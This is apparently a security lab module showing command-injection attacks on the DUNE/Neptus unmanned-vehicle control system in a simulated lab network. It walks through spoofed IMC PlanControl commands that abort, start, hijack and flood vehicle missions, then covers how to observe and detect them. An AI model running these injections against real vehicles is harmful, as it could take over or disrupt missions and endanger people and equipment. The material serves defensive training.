# 04 — Command injection

## Real-world threat

An attacker on the same network (or RF channel) sends PlanControl
messages to the vehicle. DUNE's Plan Engine processes PlanControl
from any source with no handshake, session token, or authentication.

Solnor et al. (2022, JFR) demonstrated this in field experiments
on a real USV: a laptop on the same WiFi sent spoofed commands that
overrode the legitimate operator.

The command flow in normal operation:
1. Neptus uploads a plan via PlanDB (mgid 556)
2. Neptus starts it via PlanControl (mgid 559, op=start)
3. DUNE's Plan Engine (entity 54) executes it

PlanControl fields: type (request=0, reply=1), op (start=0,
stop=1), request_id, plan_id, flags, arg, info. All plaintext.
Source address is whatever the sender puts in the header.

Neptus uses IMC address `0x5841` with src_ent=0. The vehicle
accepts PlanControl regardless of source address.


## Discover the vehicle's IMC address

```bash
tshark -i vmbr1 -Y 'imc.mgid == 350' -c 3 -T fields -e imc.src
```

Typically `0x00D1` for lauv-simulator-1.


## Attack 1 — abort current mission

Run from shore VM, Proxmox host, or any machine on labnet:

```bash
cd adversarial/scripts
python3 inject.py --target 10.10.10.11:6002 --src 0x4000 \
  plancontrol --op stop --plan-id ""
```

`0x4000` impersonates a CCU (ground station). DUNE stops whatever
plan is running.


## Attack 2 — start a plan

If the vehicle has a plan stored (uploaded earlier via PlanDB):

```bash
python3 inject.py --target 10.10.10.11:6002 --src 0x4000 \
  plancontrol --op start --plan-id "my-plan"
```


## Attack 3 — hijack with a different plan

First, start a legitimate plan from Neptus. Then abort it and
start a different one that was previously uploaded:

```bash
python3 inject.py --target 10.10.10.11:6002 --src 0x4000 --count 1 \
  plancontrol --op stop --plan-id ""
sleep 1
python3 inject.py --target 10.10.10.11:6002 --src 0x4000 --count 1 \
  plancontrol --op start --plan-id "other-plan"
```

The vehicle stops its current mission and executes a plan the
attacker chose. On a real vehicle, plans are uploaded via PlanDB
first. If no plan with that ID exists, DUNE reports an error
but the original mission is already aborted.


## Attack 4 — command flood

Disrupt mission execution by toggling start/stop at high rate:

```bash
python3 inject.py --target 10.10.10.11:6002 --src 0x4000 --rate 10 \
  plancontrol --op start --plan-id "x"
```


## Observe

DUNE logs show plan state transitions:

```bash
ssh vehicle-1 'journalctl -u dune -f' | grep -i plan
```

Neptus shows the plan state changing in the console. Wireshark:

```
imc.mgid == 559
```

Filter by source to separate legitimate commands from injected ones:

```
imc.mgid == 559 && imc.src != 0x5841
```


## Detection

- Source address allowlisting for PlanControl messages
- Command rate monitoring (normal rate: ~0.01/s; attack: 10+/s)
- Unexpected plan state transitions (plan stops without operator input)
- Cross-reference PlanControl source with known Announce addresses
